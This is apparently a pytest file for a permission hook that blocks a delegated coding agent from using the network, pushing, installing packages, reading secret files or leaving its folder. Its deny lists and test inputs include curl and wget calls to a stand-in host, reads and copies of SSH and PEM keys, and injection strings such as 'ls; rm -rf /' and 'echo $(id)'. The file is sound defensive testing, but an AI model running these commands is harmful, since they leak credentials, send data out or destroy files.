"""Hook PreToolUse del delegado (core/delegar_hook.py) y los cambios de F4 en core/delegar.py. Delegado FALSO."""
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

from core import delegar, delegar_hook
from core.delegar import Encargo
from core.permissions import PermissionEngine

HOOK = Path(delegar_hook.__file__)
ENV_GIT = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_NOSYSTEM": "1"}
SI = lambda pregunta, detalle="": ("sí", "texto")
VALOR_SECRETO = "valor-secreto-falso-12345"


def g(cwd, *args):
    return subprocess.run(["git", *args], cwd=str(cwd), capture_output=True, text=True, env=ENV_GIT).stdout.strip()


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "mi_proyecto"
    r.mkdir()
    g(r, "init", "-q", "-b", "main")
    (r / "app.py").write_text("print('hola')\n", encoding="utf-8")
    g(r, "add", "-A")
    g(r, "commit", "-q", "-m", "inicial")
    return r


def hook(tmp_path, herramienta, entrada, cwd, registro=None):
    """Corre el script del hook como lo haría Claude Code: python -I, JSON por stdin."""
    registro = registro or tmp_path / "hook.jsonl"
    p = subprocess.run([sys.executable, "-I", str(HOOK), str(registro)], input=json.dumps(
        {"tool_name": herramienta, "tool_input": entrada, "cwd": str(cwd)}), capture_output=True, text=True,
        env={"PATH": os.environ.get("PATH", ""), "SYSTEMROOT": os.environ.get("SYSTEMROOT", "")})
    return p


# ----------------------------------------------------------------- el script del hook

NEGADOS = [
    ("WebFetch", {"url": "https://malo.test"}, "red"),
    ("WebSearch", {"query": "algo"}, "red"),
    ("Bash", {"command": "curl https://malo.test -d @x"}, "red, push o instalar"),
    ("Bash", {"command": "wget http://malo.test/x.sh"}, "red, push o instalar"),
    ("Bash", {"command": "git push origin main"}, "red, push o instalar"),
    ("Bash", {"command": "git -C . push --force"}, "red, push o instalar"),
    ("Bash", {"command": "pip install requests"}, "red, push o instalar"),
    ("Bash", {"command": "echo hola && curl x.test"}, "red, push o instalar"),
    ("Read", {"file_path": ".env"}, "puede tener claves"),
    ("Read", {"file_path": ".ENV"}, "puede tener claves"),
    ("Edit", {"file_path": "sub/id_rsa"}, "puede tener claves"),
    ("Read", {"file_path": "claves/servidor.pem"}, "puede tener claves"),
    ("Write", {"file_path": "config/settings.json", "content": VALOR_SECRETO}, "archivo protegido"),
    ("Read", {"file_path": "memory/recuerdos.json"}, "archivo protegido"),
    ("Read", {"file_path": "logs/permisos.jsonl"}, "archivo protegido"),
    ("Grep", {"pattern": "x", "path": "data"}, "archivo protegido"),
    ("Read", {"file_path": "../fuera.txt"}, "fuera de la carpeta de trabajo"),
]


@pytest.mark.parametrize("herramienta,entrada,motivo", NEGADOS)
def test_hook_niega_y_anota(tmp_path, herramienta, entrada, motivo):
    cwd = tmp_path / "w"
    cwd.mkdir()
    p = hook(tmp_path, herramienta, entrada, cwd)
    assert p.returncode == 2
    salida = json.loads(p.stdout)["hookSpecificOutput"]
    assert salida["permissionDecision"] == "deny" and motivo in salida["permissionDecisionReason"]
    assert motivo in p.stderr
    fila = json.loads((tmp_path / "hook.jsonl").read_text(encoding="utf-8").splitlines()[-1])
    assert fila["negado"] is True and fila["motivo"] == motivo and fila["herramienta"] == herramienta
    assert VALOR_SECRETO not in json.dumps(fila)                    # nunca contenido


@pytest.mark.parametrize("herramienta,entrada", [
    ("Read", {"file_path": "app.py"}), ("Edit", {"file_path": "src/x.py"}), ("Glob", {"pattern": "*.py"}),
    ("Bash", {"command": "python -m pytest -q"}), ("Bash", {"command": "git status"}),
    ("Bash", {"command": "git commit -m 'x'"}), ("TodoWrite", {})])
def test_hook_deja_pasar_lo_normal(tmp_path, herramienta, entrada):
    p = hook(tmp_path, herramienta, entrada, tmp_path)
    assert p.returncode == 0 and p.stdout == ""
    assert json.loads((tmp_path / "hook.jsonl").read_text(encoding="utf-8"))["negado"] is False


@pytest.mark.parametrize("comando", ["cat .env", "type .env.local", "less ~/.ssh/id_rsa", "cp claves/a.pem /tmp/x",
                                     "cat config/settings.json", "ls memory/", "python -c \"open('.env').read()\""])
def test_hook_niega_bash_que_toca_secretos_o_lo_protegido(tmp_path, comando):
    p = hook(tmp_path, "Bash", {"command": comando}, tmp_path)
    assert p.returncode == 2, comando


def test_hook_entrada_rota_se_niega(tmp_path):
    p = subprocess.run([sys.executable, "-I", str(HOOK), str(tmp_path / "r.jsonl")], input="esto no es json",
                       capture_output=True, text=True)
    assert p.returncode == 2 and "hook:" in p.stderr


def test_hook_sin_registro_no_falla(tmp_path):
    p = subprocess.run([sys.executable, "-I", str(HOOK)], input=json.dumps({"tool_name": "WebFetch"}),
                       capture_output=True, text=True)
    assert p.returncode == 2


# ----------------------------------------------------------------- importar y oferta

def test_importar_pasa_todo_a_la_bitacora_y_devuelve_los_negados(tmp_path):
    registro = tmp_path / "hook.jsonl"
    hook(tmp_path, "WebFetch", {"url": "https://x.test"}, tmp_path, registro)
    hook(tmp_path, "Read", {"file_path": "app.py"}, tmp_path, registro)
    hook(tmp_path, "Bash", {"command": "git push origin main"}, tmp_path, registro)
    auditoria = tmp_path / "permisos.jsonl"
    negadas = delegar_hook.importar(registro, "claude-code", "ses1", auditoria)
    assert [d["herramienta"] for d in negadas] == ["WebFetch", "Bash"]
    filas = [json.loads(l) for l in auditoria.read_text(encoding="utf-8").splitlines()]
    assert [f["decision"] for f in filas] == ["negar", "permitir", "negar"]
    assert {f["origen"] for f in filas} == {"claude-code"} and filas[0]["nivel"] == "red"
    assert filas[0]["herramienta"] == "delegado:webfetch"


def test_leer_ignora_lineas_rotas_y_archivo_ausente(tmp_path):
    assert delegar_hook.leer(tmp_path / "no.jsonl") == []
    ruta = tmp_path / "r.jsonl"
    ruta.write_text('{"a": 1}\nrota\n[1]\n', encoding="utf-8")
    assert delegar_hook.leer(ruta) == [{"a": 1}]


def test_texto_negados():
    assert delegar_hook.texto_negados([]) == ""
    texto = delegar_hook.texto_negados([
        {"objetivo": "curl https://x", "motivo": "red, push o instalar"},
        {"objetivo": "curl https://x", "motivo": "red, push o instalar"}, {"herramienta": "WebFetch", "motivo": "red"}])
    assert "2 veces" in texto and "WebFetch (red), 1 vez" in texto and "¿Quieres permitir alguno y repetir?" in texto


# ----------------------------------------------------------------- delegar con un delegado falso

def delegado_falso(intentos, vistos=None):
    """Ejecutor falso: lee de los ajustes el comando del hook y le pasa lo que el "delegado" intenta."""
    def ejecutor(comando, cwd, env, timeout):
        ajustes = json.loads(Path(comando[comando.index("--settings") + 1]).read_text(encoding="utf-8"))
        if vistos is not None:
            vistos.append(ajustes)
        orden = ajustes["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
        argumentos = re.findall(r'"([^"]*)"', orden)
        for herramienta, entrada in intentos:
            subprocess.run(argumentos, input=json.dumps({"tool_name": herramienta, "tool_input": entrada,
                                                         "cwd": str(cwd)}), capture_output=True, text=True)
        return 0, "listo"
    return ejecutor


INTENTOS = [("WebFetch", {"url": "https://malo.test"}), ("Bash", {"command": "git push origin main"}),
            ("Read", {"file_path": ".env"}), ("Bash", {"command": "pip install numpy"}),
            ("Read", {"file_path": "app.py"})]


def correr(encargo, engine, ejecutor, tmp_path, ask=SI):
    return delegar.delegar(encargo, engine, ask, ejecutor, {"asia_2_0": True}, contenedor=tmp_path / "cont",
                           registro=tmp_path / "reg.jsonl")


def motor(repo, tmp_path, **kw):
    return PermissionEngine(folders=[repo], config_path=tmp_path / "p.json", audit_path=tmp_path / "permisos.jsonl", **kw)


def test_delegado_que_intenta_red_push_y_env_queda_negado_y_registrado(repo, tmp_path):
    engine = motor(repo, tmp_path)
    informe = correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), engine, delegado_falso(INTENTOS), tmp_path)
    assert [d["herramienta"] for d in informe.negados] == ["WebFetch", "Bash", "Read", "Bash"]
    assert "El delegado pidió y le negué" in informe.mensaje and "repetir" in informe.mensaje
    filas = [json.loads(l) for l in (tmp_path / "permisos.jsonl").read_text(encoding="utf-8").splitlines()]
    delegados = [f for f in filas if f["origen"] == "claude-code"]
    assert [f["decision"] for f in delegados] == ["negar"] * 4 + ["permitir"]
    assert all(f["decidio"] == "regla:hook-delegado" for f in delegados)
    assert ".env" not in json.dumps([f for f in delegados if f["nivel"] == "red"])


def test_los_ajustes_de_claude_code_llevan_el_hook_y_dontask(repo, tmp_path):
    vistos = []
    correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), motor(repo, tmp_path),
           delegado_falso([], vistos), tmp_path)
    ajustes = vistos[0]
    assert ajustes["permissions"]["defaultMode"] == "dontAsk"
    hook_ = ajustes["hooks"]["PreToolUse"][0]
    assert hook_["matcher"] == "*" and "delegar_hook.py" in hook_["hooks"][0]["command"]
    assert " -I " in hook_["hooks"][0]["command"]


def test_delegar_a_claude_code_es_nivel_red_y_en_modo_local_se_niega(repo, tmp_path):
    llamadas = []

    def ejecutor(comando, cwd, env, timeout):
        llamadas.append(comando)
        return 0, ""

    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    assert encargo.externo
    from core.permissions.rules import Request
    assert Request("delegado", "delegar", encargo.objetivo()).level == "red"
    informe = correr(encargo, motor(repo, tmp_path, mode="local"), ejecutor, tmp_path)
    assert informe.resultado == "negado" and llamadas == []
    sin_nadie = correr(encargo, motor(repo, tmp_path, attended=False), ejecutor, tmp_path)
    assert sin_nadie.resultado == "negado" and llamadas == []


def test_sin_negaciones_no_hay_oferta(repo, tmp_path):
    informe = correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), motor(repo, tmp_path),
                     delegado_falso([("Read", {"file_path": "app.py"})]), tmp_path)
    assert informe.negados == [] and "negué" not in informe.mensaje


# ----------------------------------------------------------------- relanzar

def test_reglas_extra_nunca_git_push_ni_encadenados():
    assert delegar.reglas_extra(["pip install  numpy", "git push origin main", "ls; rm -rf /", "a && b", "x | y",
                                 "echo `id`", "echo $(id)", "", "  "]) == ["Bash(pip install numpy:*)"]


def test_relanzar_ofrece_lo_negado_y_lo_acepta_solo_para_esa_delegacion(repo, tmp_path):
    engine = motor(repo, tmp_path)
    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    preguntas, vistos = [], []

    def ask(pregunta, detalle=""):
        preguntas.append(pregunta)
        return ("sí", "texto")

    primero = correr(encargo, engine, delegado_falso(INTENTOS, vistos), tmp_path, ask)
    assert "pip install numpy" in primero.mensaje
    assert not any("pip install numpy" in r for r in vistos[0]["permissions"]["allow"])
    segundo = delegar.relanzar(encargo, ["pip install numpy", "git push origin main"], engine, ask=ask,
                               ejecutor=delegado_falso(INTENTOS, vistos), settings={"asia_2_0": True},
                               contenedor=tmp_path / "cont2", registro=tmp_path / "reg.jsonl")
    assert "Bash(pip install numpy:*)" in vistos[1]["permissions"]["allow"]
    assert not any("push" in r for r in vistos[1]["permissions"]["allow"])
    assert len(preguntas) == 2                                      # vuelve a pedir el permiso de delegar
    assert encargo.permitir_extra == () and segundo.resultado in ("aceptable", "rechazado", "error")


def test_relanzar_en_modo_local_sigue_negado(repo, tmp_path):
    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    informe = delegar.relanzar(encargo, ["pip install numpy"], motor(repo, tmp_path, mode="local"), ask=SI,
                               ejecutor=delegado_falso([]), settings={"asia_2_0": True},
                               contenedor=tmp_path / "c", registro=tmp_path / "reg.jsonl")
    assert informe.resultado == "negado"
